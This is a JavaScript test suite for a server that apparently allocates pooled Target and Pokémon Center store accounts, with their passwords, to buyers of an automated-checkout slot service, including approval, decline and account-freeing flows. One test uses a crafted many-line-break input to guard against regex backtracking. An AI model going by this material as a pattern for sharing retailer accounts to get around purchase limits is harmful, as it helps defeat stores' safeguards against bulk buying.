  });
  await test("a license whose Target and Pokémon Center slots were raised can be given that many accounts (2026-10-12; per store, 2026-11-18)", async () => {
    // At its limit of 10 (the tests' ASSIGNED_LIMIT) until the owner approves more slots at Target or Pokémon Center: then as
    // many as those two stores' limits together. Costco's doesn't count: it never checks out on Use Assigned Account.
    assert.equal((await slots("/slots/request", ginaKey, { stores: { target: 30, pokemoncenter: 25, costco: 50 }, name: "Gina" })).status, 200);
    const link = slotLink(await new Promise((ok) => setTimeout(() => ok(webhookPosts.at(-1).content), 300)));
    const send = async (names, batch) => {
      const before = webhookPosts.length;
      const files = [{ store: "Target", storeKey: "target", kind: "profiles", text: slotCsv(names.map((n) => slotRow(n, n.replace(" ", "").toLowerCase() + "@example.com"))), assigned: names.length }];
      const r = await (await slots("/submissions", ginaKey, { files, name: "Gina", slots: names.length, batch: batch + rid(), stores: [{ name: "Target", n: names.length, seller: names.length }] })).json();
      return { r, m: webhookPosts.slice(before).find((x) => x.content.startsWith("📦")) };
    };
    await slotPost(link, "approve", { target: 20, pokemoncenter: 20, costco: 50 });
    assert.deepEqual((await (await slots("/slots/limit", ginaKey)).json()).stores, { target: 20, pokemoncenter: 20, costco: 50 });
    let { r, m } = await send(["Jo J0"], "asg5c");
    assert.deepEqual(r.accounts, { Target: { asked: 1, got: 0 } }, "only Costco's raised: still 10");
    assert.match(m.content, /\nTarget 1 \(1 needs an account: this license is at its limit of 10\)\n/);
    await slotPost(link, "approve", { target: 7, pokemoncenter: 5, costco: 50 });
    assert.deepEqual(await (await slots("/slots/limit", ginaKey)).json().then((x) => [x.limit, x.stores]), [5, { target: 7, pokemoncenter: 5, costco: 50 }],
      "an older FAFO gets the smallest store's");
    ({ r, m } = await send(["Jo J0", "Jo J1", "Jo J2"], "asg5c2"));
    assert.deepEqual(r.accounts, { Target: { asked: 3, got: 2 } }, "past 10 now: Target's 7 and Pokémon Center's 5");
    assert.match(m.content, /\nTarget 3 \(2 assigned accounts, 1 needs an account: this license is at its limit of 12\)\n/);
    const mine = listGiven(await accounts()).filter((a) => a.key_last4 === ginaKey.slice(-4));
    assert.equal(mine.length, 12);
    // As it was for the tests after: those two back on the list, and the slot limits back to the default.
    for (const a of mine.filter((x) => /^Jo J/.test(x.profile))) assert.equal((await admin("/admin/accounts/free", { email: a.email })).status, 200);
    await slotPost(link, "deny");
    assert.deepEqual((await (await slots("/slots/limit", ginaKey)).json()).stores, { target: 20, pokemoncenter: 20, costco: 20 });
    assert.equal(listGiven(await accounts()).filter((a) => a.key_last4 === ginaKey.slice(-4)).length, 10);
    // Back at 10 (each store's limit is the default again): nothing more for it.
    ({ r } = await send(["Jo J3"], "asg5d"));
    assert.deepEqual(r.accounts, { Target: { asked: 1, got: 0 } });
  });
  await test("a logins file of many line breaks then a letter gets its accounts' lines at once (no regex that backtracks)", async () => {
    // assignAccounts takes the line breaks off the end of the store's logins file before adding the accounts' lines: with
    // /[\r\n]+$/ this text took tens of seconds (the review of 1.9.159). Bob has no accounts yet; the one he gets goes back.
    assert.equal((await accounts()).stores[0].free, 3);
    const junk = "\n".repeat(300000) + "x", before = webhookPosts.length;
    const files = [{ store: "Target", storeKey: "target", kind: "profiles", text: slotCsv([slotRow("Rex R0", "rex0@example.com"), slotRow("Rex R1", "rex1@example.com")]), assigned: 1 },
      { store: "Target", kind: "logins", text: junk }];
    const at = Date.now(), res = await slots("/submissions", bobKey, { files, name: "Bob", slots: 2, batch: "asg5e" + rid(), stores: [{ name: "Target", n: 2, seller: 1 }] }), ms = Date.now() - at;
    assert.equal(res.status, 200, await res.clone().text());
    assert.ok(ms < 3000, `answered in ${ms} ms`);
    assert.deepEqual((await res.json()).accounts, { Target: { asked: 1, got: 1 } });
    const m = webhookPosts.slice(before).find((x) => x.content.startsWith("📦")), em = emailsOf(aycdOf(m)[0]);
    assert.ok(/^pool\d+@outlook\.com$/.test(em[1]), em);
    assert.equal(plain(m).find((f) => f.name === "bob-target-logins.txt").text, `${junk}\r\n${em[1]}:Test-Pw-1!`, "its line after the text as sent");
    assert.equal((await admin("/admin/accounts/free", { email: em[1] })).status, 200);
    assert.equal((await accounts()).stores[0].free, 3);
    assert.ok(!listGiven(await accounts()).some((a) => a.key_last4 === bobKey.slice(-4)));
  });
  await test("the list running out: the rest wait for an account", async () => {
    assert.equal((await accounts()).stores[0].free, 3);
    const rows = Array.from({ length: 4 }, (_, i) => slotRow(`Ida I${i}`, `ida${i}@example.com`));
    const files = [{ store: "Target", storeKey: "target", kind: "profiles", text: slotCsv(rows), assigned: 4 }];
    const r = await (await slots("/submissions", bobKey, { files, name: "Bob", slots: 4, batch: "asg6" + rid(), stores: [{ name: "Target", n: 4, seller: 4 }] })).json();
    assert.deepEqual(r.accounts, { Target: { asked: 4, got: 3 } });
    assert.equal((await accounts()).stores[0].free, 0);
    assert.match(webhookPosts.at(-1).content, /^🚫 \*\*No accounts left\*\*/, "and told again when it runs out");
    assert.match(webhookPosts.at(-2).content, /^📦 /, "not told it's low a second time");
    const all = listGiven(await accounts()).map((a) => a.email);
    assert.equal(new Set(all).size, all.length, "no account given twice"); assert.equal(all.length, 13);
  });
  await test("pulling a slot tells the owner which account it had", async () => {
    const before = webhookPosts.length;
    const r = await (await pull(ginaKey, { keyId: "CSV", name: "Gina", slots: [{ store: "Target", profile: "Ann One", email: "Assigned account", card: "Visa 4242" }, { store: "Target", profile: "Nobody", email: "Assigned account" }] })).json();
    assert.equal(r.forwarded, true);
    const m = webhookPosts[before].content;
    assert.ok(m.includes(`Target · Ann One · ${first[0]} \\(assigned account\\) · Visa 4242`), m);
    assert.match(m, /Target · Nobody · Assigned account/);
    assert.doesNotMatch(m, /Test-Pw-1/);
  });
  await test("the owner can free an account, or all of a license's, and take one off the list", async () => {
    assert.equal((await admin("/admin/accounts/free", {})).status, 400);
    assert.deepEqual(await (await admin("/admin/accounts/free", { email: first[0].toUpperCase() })).json(), { ok: true, changed: 1 });
    assert.equal((await accounts()).stores[0].free, 1);
    assert.deepEqual(await (await admin("/admin/accounts/free", { key: bobKey })).json(), { ok: true, changed: 3 });
    assert.deepEqual(await (await admin("/admin/accounts/remove", { email: first[0] })).json(), { ok: true, changed: 1 });
    assert.deepEqual((await accounts()).stores, [{ store: "*", total: 12, free: 3, sent: 9 }]);
    assert.ok(!(await accounts()).given.some((a) => a.email === first[0] || a.key_last4 === bobKey.slice(-4)), "nor any slot's row of those");
    assert.equal((await fetch(BASE + "/admin/accounts")).status, 401);
  });
  await test("apps before 1.9.58 (no assigned count) are posted as before", async () => {
    const files = [{ store: "Target", kind: "profiles", text: slotCsv([slotRow("Jo Old", "jo@example.com")]) }];
    const r = await (await slots("/submissions", bobKey, { files, name: "Bob", slots: 1, batch: "asg7" + rid(), stores: [{ name: "Target", n: 1, seller: 1 }] })).json();
    assert.equal(r.accounts, undefined);
    const m = webhookPosts.at(-1);
    assert.match(m.content, /\nTarget 1 \(1 needs an account\)\n/); assert.deepEqual(plain(m), []); assert.deepEqual(emailsOf(aycdOf(m)[0]), ["jo@example.com"]);
  });
  await test("an offer nobody decided on expires, and its accounts are dropped", async () => {
    await slots("/accounts/offer", ginaKey, { store: "nike", storeName: "Nike", accounts: [{ email: "n1@outlook.com", password: "x1" }] });
    await new Promise((ok) => setTimeout(ok, 400));
    const link = offerLink(webhookPosts.at(-1).content);
    await new Promise((ok) => setTimeout(ok, 8200));   // ACCOUNT_OFFER_TTL_MS is 8000 here
    const html = await (await offerPost(link, "add")).text();
    assert.match(html, /Expired before it was added/); assert.doesNotMatch(html, /n1@outlook\.com/);
    assert.ok(!(await accounts()).stores.some((x) => x.store === "nike"), "nothing added");
    assert.equal((await accounts()).offers.find((o) => o.store === "nike").status, "expired");
  });
  await test("once accounts are freed, running out is told again", async () => {
    assert.equal((await accounts()).stores[0].free, 3);
    const rows = Array.from({ length: 3 }, (_, i) => slotRow(`Kay K${i}`, `kay${i}@example.com`));
    const before = webhookPosts.length;
    const r = await (await slots("/submissions", bobKey, { files: [{ store: "Target", storeKey: "target", kind: "profiles", text: slotCsv(rows), assigned: 3 }], name: "Bob", slots: 3, batch: "asg8" + rid(), stores: [{ name: "Target", n: 3, seller: 3 }] })).json();
    assert.deepEqual(r.accounts, { Target: { asked: 3, got: 3 } });
    const after = webhookPosts.slice(before).map((m) => m.content.slice(0, 2));
    assert.deepEqual(after, ["📦", "🚫"], "the batch, then one message that it ran out (not a second one that it's low)");
  });
  await test("refusing sent accounts adds nothing", async () => {
    await slots("/accounts/offer", ginaKey, { store: "walmart", storeName: "Walmart", accounts: [{ email: "w1@outlook.com", password: "x1" }] });
    await new Promise((ok) => setTimeout(ok, 400));
    const link = offerLink(webhookPosts.at(-1).content);
    assert.match(await (await offerPost(link, "refuse")).text(), /Refused\. Nothing was added\./);
    assert.ok(!(await accounts()).stores.some((x) => x.store === "walmart"));
  });
  console.log("\nOne list for Target and Pokémon Center (2026-10-13)");
  // Ivan sends the owner's accounts; Hana is a buyer. Slots on Use Assigned Account come with no email of their own. The
  // tests above left the list with none free, so the accounts sent here are the ones given out.
  let hanaKey, ivanKey;
  const offerAdd = async (key, store, storeName, list, added) => {
    assert.equal((await slots("/accounts/offer", key, { store, storeName, accounts: list })).status, 200);
    await new Promise((ok) => setTimeout(ok, 400));
    const link = offerLink(webhookPosts.at(-1).content); assert.ok(link, webhookPosts.at(-1).content);
    const html = await (await offerPost(link, "add")).text();
    assert.match(html, new RegExp(`Added ${added ?? "\\d+"} to your list`));
    return html;
  };
  const batchPost = (from) => webhookPosts.slice(from).find((m) => m.content.startsWith("📦"));
  const pcFile = (names, assigned) => ({ store: "Pokémon Center", storeKey: "pokemoncenter", kind: "profiles", text: slotCsv(names.map((n) => slotRow(n, ""))), assigned: assigned ?? names.length });
  const tgFile = (names) => ({ store: "Target", storeKey: "target", kind: "profiles", text: slotCsv(names.map((n) => slotRow(n, ""))), assigned: names.length });
  const given = async () => (await accounts()).given.filter((a) => a.key_last4 === hanaKey.slice(-4));
  const stockOf = async () => (await accounts()).stores.find((x) => x.store === "*");
  // Each account's password, whichever store it was sent for: it's what Target's logins file gets.
  const PW = { "tgt1@outlook.com": "Tgt-Pw-1!", "tgt2@outlook.com": "Tgt-Pw-2!", "pc1@outlook.com": "Pc-Pw-1!", "pc2@outlook.com": "Pc-Pw-2!", "pc3@outlook.com": "Pc-Pw-3!" };
  const ours = /^(tgt[12]|pc[123]|lia\.tgt)@outlook\.com$/;
  let tA, tB;
  await test("accounts sent for Target or for Pokémon Center go on one list, for both", async () => {
    hanaKey = await newKey("hana"); ivanKey = await newKey("ivan");
    const s0 = await stockOf();
    assert.equal(s0.free, 0, "none free from the tests above");
    await offerAdd(ivanKey, "target", "Target", ["tgt1", "tgt2"].map((n) => ({ email: `${n}@outlook.com`, password: PW[`${n}@outlook.com`] })), 2);
    const html = await offerAdd(ivanKey, "pokemoncenter", "Pokémon Center", ["pc1", "pc2", "pc3"].map((n) => ({ email: `${n}@outlook.com`, password: PW[`${n}@outlook.com`] })), 3);
    assert.match(html, /3 accounts for Use Assigned Account at Target and Pokémon Center/);
    assert.match(html, /Your list: \d+ accounts, 5 free\./);
    await new Promise((ok) => setTimeout(ok, 300));
    assert.match(webhookEdits.at(-1).content, /^✅ \*\*Added 3 accounts to your list\*\* for Use Assigned Account/, "no store named");
    assert.deepEqual((await accounts()).stores.map((x) => x.store), ["*"], "no store's own list for them");
    assert.deepEqual(await stockOf(), { ...s0, total: s0.total + 5, free: 5 });
  });
  await test("in one batch, a profile's slots at both stores get one account; another profile gets its own", async () => {
    const before = webhookPosts.length;
    // The app sends Pokémon Center before Target; Hana C has no Target slot.
    const files = [pcFile(["Hana A", "Hana C", "Hana B"]), tgFile(["Hana A", "Hana B"])];
    const r = await (await slots("/submissions", hanaKey, { files, name: "Hana", slots: 5, batch: "one1" + rid(),
      stores: [{ name: "Pokémon Center", n: 3, seller: 3 }, { name: "Target", n: 2, seller: 2 }] })).json();
    assert.deepEqual(r.accounts, { "Pokémon Center": { asked: 3, got: 3, reused: 2 }, Target: { asked: 2, got: 2 } });
    const m = batchPost(before);
    assert.match(m.content, /\nPokémon Center 3 \(3 assigned accounts, 2 reused from Target\) · Target 2 \(2 assigned accounts\)\n/);
    const [tgLog, ...more] = plain(m), [pcA, tgA] = aycdOf(m);
    assert.equal(more.length, 0, "only Target's logins file: Pokémon Center's email is on its AYCD profiles");
    [tA, tB] = emailsOf(tgA);
    assert.ok(ours.test(tA) && ours.test(tB) && tA !== tB, [tA, tB]);
    assert.equal(tgLog.text, `${tA}:${PW[tA]}\r\n${tB}:${PW[tB]}`, "each with its own password");
    const pc = emailsOf(pcA);
    assert.deepEqual(pcA.map((x) => x.name), ["Hana A", "Hana C", "Hana B"], "rows in the order sent");
    assert.equal(pc[0], tA); assert.equal(pc[2], tB); assert.ok(ours.test(pc[1]) && ![tA, tB].includes(pc[1]), pc);
    assert.deepEqual(pcA.map((x) => [x.name, x.shippingAddress.email, x.billingAddress.email]), [["Hana A", tA, tA], ["Hana C", pc[1], pc[1]], ["Hana B", tB, tB]]);
    assert.equal((await stockOf()).free, 2, "three accounts given: one each for Hana A, B and C");
    const g = await given();
    assert.deepEqual(listGiven({ given: g }).map((a) => [a.email, a.profile]).sort(), [[tA, "Hana A"], [tB, "Hana B"], [pc[1], "Hana C"]].sort(), "each profile has one");
    assert.deepEqual(g.filter((a) => a.store !== "*").map((a) => [a.store, a.email, a.profile, a.reused]).sort(),
      [["pokemoncenter", tA, "Hana A", 1], ["pokemoncenter", tB, "Hana B", 1], ["pokemoncenter", pc[1], "Hana C", 1], ["target", tA, "Hana A", 1], ["target", tB, "Hana B", 1]].sort(),
      "and each slot a row of its own, which isn't one of the owner's accounts");
  });
  await test("a profile's Target slot sent after its Pokémon Center slot gets the same account", async () => {
    // Hana C's account came for her Pokémon Center slot above.
    const c = listGiven({ given: await given() }).find((a) => a.profile === "Hana C").email, before = webhookPosts.length, free = (await stockOf()).free;
    const r = await (await slots("/submissions", hanaKey, { files: [tgFile(["Hana C"])], name: "Hana", slots: 1, batch: "one2" + rid(), stores: [{ name: "Target", n: 1, seller: 1 }] })).json();
    assert.deepEqual(r.accounts, { Target: { asked: 1, got: 1, reused: 1 } });
    const m = batchPost(before);
    assert.match(m.content, /\nTarget 1 \(1 assigned account, 1 reused from Pokémon Center\)\n/);
    assert.equal(emailsOf(aycdOf(m)[0])[0], c); assert.equal(plain(m)[0].text, `${c}:${PW[c]}`, "its own password, in Target's logins file");
    assert.equal((await stockOf()).free, free, "no second account taken from the list");
  });
  await test("a slot sent again takes its account along, and pulling it finds the account at its store", async () => {
    const before = webhookPosts.length;
    const r = await (await slots("/submissions", hanaKey, { files: [pcFile(["Hana A"])], name: "Hana", slots: 1, batch: "one3" + rid(), stores: [{ name: "Pokémon Center", n: 1, seller: 1 }] })).json();
    assert.deepEqual(r.accounts, { "Pokémon Center": { asked: 1, got: 1 } });
    const m = batchPost(before);
    assert.match(m.content, /\nPokémon Center 1 \(1 assigned account, 1 they had before\)\n/);
    assert.equal(emailsOf(aycdOf(m)[0])[0], tA); assert.deepEqual(plain(m), [], "no logins file");
    const p0 = webhookPosts.length;
    await pull(hanaKey, { keyId: "CSV", name: "Hana", slots: [{ store: "Pokémon Center", profile: "Hana A", email: "Assigned account", card: "Visa 4242" }] });
    assert.ok(webhookPosts[p0].content.includes(`Pokémon Center · Hana A · ${tA} \\(assigned account\\)`), webhookPosts[p0].content);
    assert.doesNotMatch(webhookPosts[p0].content, /Pw-/);
  });
  await test("an email sent for both stores is one account on the list, with the password it came with first", async () => {
    const s0 = await stockOf();
    await offerAdd(ivanKey, "target", "Target", [{ email: "lia.tgt@outlook.com", password: "Tgt-Pw-3!" }], 1);
    const html = await offerAdd(ivanKey, "pokemoncenter", "Pokémon Center", [{ email: "LIA.TGT@outlook.com", password: "Inbox-Pw-3!" }], 0);
    assert.match(html, /Added 0 to your list\. 1 was already on it\./);
    assert.deepEqual(await stockOf(), { ...s0, total: s0.total + 1, free: s0.free + 1 });
    PW["lia.tgt@outlook.com"] = "Tgt-Pw-3!";
  });
  await test("a batch that doesn't reach the channel gives nothing out; sent again, it picks again", async () => {
    const batch = "one4" + rid(), s0 = await stockOf(), g0 = (await given()).length;
    const send = () => slots("/submissions", hanaKey, { files: [pcFile(["Hana D"]), tgFile(["Hana D"])], name: "Hana", slots: 2, batch,
      stores: [{ name: "Pokémon Center", n: 1, seller: 1 }, { name: "Target", n: 1, seller: 1 }] });
    webhookFail.push(500);
    assert.equal((await send()).status, 502);
    assert.deepEqual(await stockOf(), s0, "back on the list");
    assert.equal((await given()).length, g0, "and no slot's row of it is left");
    const before = webhookPosts.length;
    const r = await (await send()).json();
    assert.deepEqual(r.accounts, { "Pokémon Center": { asked: 1, got: 1, reused: 1 }, Target: { asked: 1, got: 1 } }, "Target first, then Pokémon Center reuses it");
    const [pcL, tgL] = aycdOf(batchPost(before)).map(emailsOf);
    assert.equal(pcL[0], tgL[0], "one account for both"); assert.ok(ours.test(pcL[0]));
    assert.equal((await stockOf()).free, s0.free - 1);
  });
  await test("with the list out, a profile's account still goes to its slots, and slots left without one come last", async () => {
    assert.equal((await stockOf()).free, 2);
    const before = webhookPosts.length;
    const r = await (await slots("/submissions", hanaKey, { files: [pcFile(["Hana E", "Hana F", "Hana G", "Hana B"])], name: "Hana", slots: 4, batch: "one5" + rid(),
      stores: [{ name: "Pokémon Center", n: 4, seller: 4 }] })).json();
    assert.deepEqual(r.accounts, { "Pokémon Center": { asked: 4, got: 3 } });
    const m = batchPost(before), list = aycdOf(m)[0], em = emailsOf(list);
    assert.deepEqual(plain(m), [], "no logins file");
    assert.match(m.content, /\nPokémon Center 4 \(3 assigned accounts, 1 they had before, 1 needs an account: your list has none\)\n/);
    assert.deepEqual(list.map((x) => x.name), ["Hana E", "Hana F", "Hana B", "Hana G"]);
    assert.ok(ours.test(em[0]) && ours.test(em[1]) && em[0] !== em[1], em); assert.equal(em[2], tB); assert.equal(em[3], "");
    assert.equal((await stockOf()).free, 0);
    assert.match(webhookPosts.at(-1).content, /^🚫 \*\*No accounts left\*\* on your list for Use Assigned Account\./, "the owner is told");
  });
  await test("an account given to one buyer never goes to another, at either store", async () => {
    const before = webhookPosts.length;
    const r = await (await slots("/submissions", bobKey, { files: [pcFile(["Bob P"]), tgFile(["Bob P"])], name: "Bob", slots: 2, batch: "one6" + rid(),
      stores: [{ name: "Pokémon Center", n: 1, seller: 1 }, { name: "Target", n: 1, seller: 1 }] })).json();
    assert.deepEqual(r.accounts, { "Pokémon Center": { asked: 1, got: 0 }, Target: { asked: 1, got: 0 } });
    assert.match(batchPost(before).content, /\nPokémon Center 1 \(1 needs an account: your list has none\) · Target 1 \(1 needs an account: your list has none\)\n/);
    const all = (await accounts()).given, owner = new Map(listGiven({ given: all }).map((a) => [a.email, a.key_last4]));
    assert.ok(all.every((a) => owner.get(a.email) === a.key_last4), "every slot's row is its account's buyer's");
    assert.equal(new Set(listGiven({ given: all }).map((a) => a.email)).size, listGiven({ given: all }).length, "and each account is given once");
  });
  await test("a license's limit counts an account once, however many of its slots use it", async () => {
    const g = await given();
    assert.equal(listGiven({ given: g }).length, 6, "Hana A to F");
    assert.ok(g.length > 6, "with more slots' rows than that");
  });
  await test("freeing a license's accounts by hand puts them back, and drops every slot's row of them", async () => {
    const s0 = await stockOf();
    assert.equal((await admin("/admin/accounts/free", { key: hanaKey })).status, 200);
    assert.deepEqual(await given(), []);
    assert.deepEqual(await stockOf(), { ...s0, free: s0.free + 6, sent: s0.sent - 6 });
    const d = await accounts();
    assert.ok(!d.given.some((a) => a.reused && !listGiven(d).some((m) => m.email === a.email)), "no slot's row left without its account");
  });
  await test("declining a batch puts its accounts back on the list, with every slot's row of them", async () => {
    const s0 = await stockOf(), before = webhookPosts.length;
    const r = await (await slots("/submissions", hanaKey, { files: [tgFile(["Hana Q"]), pcFile(["Hana Q"])], name: "Hana", slots: 2, batch: "dcl" + rid(),
      stores: [{ name: "Target", n: 1, seller: 1 }, { name: "Pokémon Center", n: 1, seller: 1 }] })).json();
    assert.deepEqual(r.accounts, { Target: { asked: 1, got: 1 }, "Pokémon Center": { asked: 1, got: 1, reused: 1 } });
    assert.equal((await given()).length, 3, "the account, and its Target and Pokémon Center slots' rows");
    const link = approveLink(batchPost(before).content);
    assert.match(await (await approvePost(link, "decline-ask")).text(), /The 1 account given to them goes back on your list\./);
    assert.match(await (await approvePost(link, "decline")).text(), /Declined\. Their FAFO now shows these slots as Declined\. 1 account given to them is back on your list\./);
    assert.deepEqual(await given(), []);
    assert.deepEqual(await stockOf(), s0);
  });
  // The account stays with the buyer while any of their slots uses it (2026-10-07, the owner's request, for the one list),
  // so the list can't give it to a second buyer. Quinn is the buyer here (Hana has sent close to the hourly limit of batches).
  let quinnKey;
  const slotsOf = async (email) => (await accounts()).given.filter((a) => a.key_last4 === quinnKey.slice(-4) && a.email === email && a.store !== "*").map((a) => [a.store, a.batch]).sort();
  const owns = async (email) => listGiven(await accounts()).some((a) => a.key_last4 === quinnKey.slice(-4) && a.email === email);
  const pcPull = (batch, profile) => pull(quinnKey, { keyId: "CSV", name: "Quinn", batch, slots: [{ store: "Pokémon Center", profile, email: "Assigned account", card: "Visa 4242" }] });
  const sendBatch = async (files, stores) => {
    const batch = "kp" + rid(), before = webhookPosts.length;
    const r = await (await slots("/submissions", quinnKey, { files, name: "Quinn", slots: stores.reduce((n, x) => n + x.n, 0), batch, stores })).json();
    const m = batchPost(before);
    return { batch, r, m, link: approveLink(m.content), emails: aycdOf(m).map(emailsOf) };
  };
  const TG1 = [{ name: "Target", n: 1, seller: 1 }], PC1 = [{ name: "Pokémon Center", n: 1, seller: 1 }];
  const KEPT = "1 account stays with them: their slot at the other store in another batch uses it too.";
  await test("declining a Target batch keeps its account while the profile's Pokémon Center slot in another batch uses it", async () => {
    quinnKey = await newKey("quinn");
    const t = await sendBatch([tgFile(["Quinn K"])], TG1);
    const [[tk]] = t.emails;
    const p = await sendBatch([pcFile(["Quinn K"])], PC1);
    assert.deepEqual(p.r.accounts, { "Pokémon Center": { asked: 1, got: 1, reused: 1 } });
    assert.equal(p.emails[0][0], tk, "the Pokémon Center slot checks out with the same account");
    const s0 = await stockOf();
    const ask = await (await approvePost(t.link, "decline-ask")).text();
    assert.ok(ask.includes(KEPT), ask); assert.doesNotMatch(ask, /back on your list/, "nothing goes back");
    const done = await (await approvePost(t.link, "decline")).text();
    assert.ok(done.includes(`Declined. Their FAFO now shows these slots as Declined. ${KEPT}`), done);
    assert.deepEqual(await stockOf(), s0, "not back on the list");
    assert.ok(await owns(tk)); assert.deepEqual(await slotsOf(tk), [["pokemoncenter", p.batch]], "the buyer's, for the slot that uses it");
    // Declining the batch that uses it puts it back.
    const ask2 = await (await approvePost(p.link, "decline-ask")).text();
    assert.match(ask2, /The 1 account given to them goes back on your list\./, ask2); assert.doesNotMatch(ask2, /stays with them/);
    assert.match(await (await approvePost(p.link, "decline")).text(), /Declined\. Their FAFO now shows these slots as Declined\. 1 account given to them is back on your list\./);
    assert.deepEqual(await stockOf(), { ...s0, free: s0.free + 1, sent: s0.sent - 1 });
    assert.ok(!(await owns(tk))); assert.deepEqual(await slotsOf(tk), []);
  });
  await test("a slot sent again takes its account along; declining the batch it left changes nothing", async () => {
    const t = await sendBatch([tgFile(["Quinn M"])], TG1);
    const [[tm]] = t.emails;
    const p1 = await sendBatch([pcFile(["Quinn M"])], PC1);
    await pcPull(p1.batch, "Quinn M");
    const p2 = await sendBatch([pcFile(["Quinn M"])], PC1);
    assert.equal(p2.emails[0][0], tm, "the same account again");
    assert.match(p2.m.content, /\nPokémon Center 1 \(1 assigned account, 1 they had before\)\n/);
    assert.deepEqual(await slotsOf(tm), [["pokemoncenter", p2.batch], ["target", t.batch]], "its row moved to the batch it's in now");
    const s0 = await stockOf();
    const d1 = await (await approvePost(p1.link, "decline")).text();
    assert.match(d1, /Declined\. Their FAFO now shows these slots as Declined\./, d1); assert.doesNotMatch(d1, /back on your list|stays with them/, "it held nothing");
    assert.deepEqual(await slotsOf(tm), [["pokemoncenter", p2.batch], ["target", t.batch]]);
    assert.ok((await (await approvePost(p2.link, "decline")).text()).includes(KEPT), "the Target slot still uses it");
    assert.deepEqual(await slotsOf(tm), [["target", t.batch]]); assert.deepEqual(await stockOf(), s0);
    assert.match(await (await approvePost(t.link, "decline")).text(), /1 account given to them is back on your list\./);
    assert.deepEqual(await slotsOf(tm), []); assert.deepEqual(await stockOf(), { ...s0, free: s0.free + 1, sent: s0.sent - 1 });
  });
  await test("a slot sent again whose batch doesn't reach the channel leaves its account where it was", async () => {
    const t = await sendBatch([tgFile(["Quinn N"])], TG1);
    const [[tn]] = t.emails;
    const p1 = await sendBatch([pcFile(["Quinn N"])], PC1);
    await pcPull(p1.batch, "Quinn N");
    webhookFail.push(500);
    assert.equal((await slots("/submissions", quinnKey, { files: [pcFile(["Quinn N"])], name: "Quinn", slots: 1, batch: "kpf" + rid(), stores: PC1 })).status, 502);
    assert.deepEqual(await slotsOf(tn), [["pokemoncenter", p1.batch], ["target", t.batch]], "still in the batch that reached the channel");
    const s0 = await stockOf();
    assert.ok((await (await approvePost(t.link, "decline")).text()).includes(KEPT));
    assert.match(await (await approvePost(p1.link, "decline")).text(), /1 account given to them is back on your list\./);
    assert.deepEqual(await slotsOf(tn), []); assert.deepEqual(await stockOf(), { ...s0, free: s0.free + 1, sent: s0.sent - 1 });
  });
  await test("a declined Target slot sent again gets back the account its Pokémon Center slot kept", async () => {
    const t = await sendBatch([tgFile(["Quinn R"])], TG1);
    const [[tr]] = t.emails;
    const p = await sendBatch([pcFile(["Quinn R"])], PC1);
    await approvePost(t.link, "decline");
    const s0 = await stockOf();
    const t2 = await sendBatch([tgFile(["Quinn R"])], TG1);
    assert.deepEqual(t2.r.accounts, { Target: { asked: 1, got: 1, reused: 1 } });
    assert.match(t2.m.content, /\nTarget 1 \(1 assigned account, 1 reused from Pokémon Center\)\n/);
    assert.equal(t2.emails[0][0], tr, "the same email at both stores again");
    assert.deepEqual(await stockOf(), s0, "no second account taken from the list");
    assert.deepEqual(await slotsOf(tr), [["pokemoncenter", p.batch], ["target", t2.batch]]);
    await approvePost(p.link, "decline");
    assert.deepEqual(await slotsOf(tr), [["target", t2.batch]], "the Target slot sent again keeps it");
    await approvePost(t2.link, "decline");
    assert.deepEqual(await slotsOf(tr), []); assert.deepEqual(await stockOf(), { ...s0, free: s0.free + 1, sent: s0.sent - 1 });
  });
  await test("approved, pulled and sent again: declining the new batch puts the account back", async () => {
    const t = await sendBatch([tgFile(["Quinn S"])], TG1);
    const [[ts]] = t.emails;
    const p = await sendBatch([pcFile(["Quinn S"])], PC1);
    await approvePost(t.link, "decline");
    await approvePost(p.link, "approve");
    await pcPull(p.batch, "Quinn S");
    const p3 = await sendBatch([pcFile(["Quinn S"])], PC1);
    assert.deepEqual(await slotsOf(ts), [["pokemoncenter", p3.batch]]);
    const s0 = await stockOf();
    assert.match(await (await approvePost(p3.link, "decline-ask")).text(), /The 1 account given to them goes back on your list\./);
    assert.match(await (await approvePost(p3.link, "decline")).text(), /1 account given to them is back on your list\./);
    assert.deepEqual(await slotsOf(ts), []); assert.deepEqual(await stockOf(), { ...s0, free: s0.free + 1, sent: s0.sent - 1 });
  });
  await test("freeing an account by hand: by its email, every slot's row goes; with a store, that slot's only", async () => {
    const t = await sendBatch([tgFile(["Quinn P"]), pcFile(["Quinn P"])], [...TG1, ...PC1]);
    const [[tp], [pp]] = t.emails;
    assert.equal(pp, tp);
    assert.equal((await slotsOf(tp)).length, 2);
    assert.equal((await admin("/admin/accounts/free", { email: tp })).status, 200);
    assert.deepEqual(await slotsOf(tp), [], "neither slot has it"); assert.ok(!(await owns(tp)));
    await approvePost(t.link, "decline");
    const u = await sendBatch([tgFile(["Quinn V"]), pcFile(["Quinn V"])], [...TG1, ...PC1]);
    const [[tv]] = u.emails, s0 = await stockOf();
    assert.equal((await admin("/admin/accounts/free", { email: tv, store: "target" })).status, 200);
    assert.deepEqual(await slotsOf(tv), [["pokemoncenter", u.batch]], "only the Target slot's row goes"); assert.ok(await owns(tv)); assert.deepEqual(await stockOf(), s0);
    assert.equal((await admin("/admin/accounts/free", { email: tv, store: "pokemoncenter" })).status, 200);
    assert.deepEqual(await slotsOf(tv), []); assert.ok(!(await owns(tv)), "with no slot left, it's back on the list");
    assert.deepEqual(await stockOf(), { ...s0, free: s0.free + 1, sent: s0.sent - 1 });
    await approvePost(u.link, "decline");
  });
  await test("declining the old batch while the slot sent again is posting leaves the account with the new one", async () => {
    const t = await sendBatch([tgFile(["Quinn U"])], TG1);
    const [[tu]] = t.emails;
    const p1 = await sendBatch([pcFile(["Quinn U"])], PC1);
    await pcPull(p1.batch, "Quinn U");
    webhookHang = { ms: 2500 };
    const sending = sendBatch([pcFile(["Quinn U"])], PC1);
    await new Promise((ok) => setTimeout(ok, 1000));
    assert.match(await (await approvePost(p1.link, "decline")).text(), /Declined\./);
    const p2 = await sending;
    assert.equal(p2.emails[0][0], tu);
    assert.deepEqual(await slotsOf(tu), [["pokemoncenter", p2.batch], ["target", t.batch]], "the posted batch has it; the declined one didn't free it");
    // Same with a declined Target slot sent again while its Pokémon Center batch is declined.
    await approvePost(t.link, "decline");
    assert.deepEqual(await slotsOf(tu), [["pokemoncenter", p2.batch]]); assert.ok(await owns(tu));
    webhookHang = { ms: 2500 };
    const resend = sendBatch([tgFile(["Quinn U"])], TG1);
    await new Promise((ok) => setTimeout(ok, 1000));
    await approvePost(p2.link, "decline");
    const t2 = await resend;
    assert.equal(t2.emails[0][0], tu, "it gets its account back");
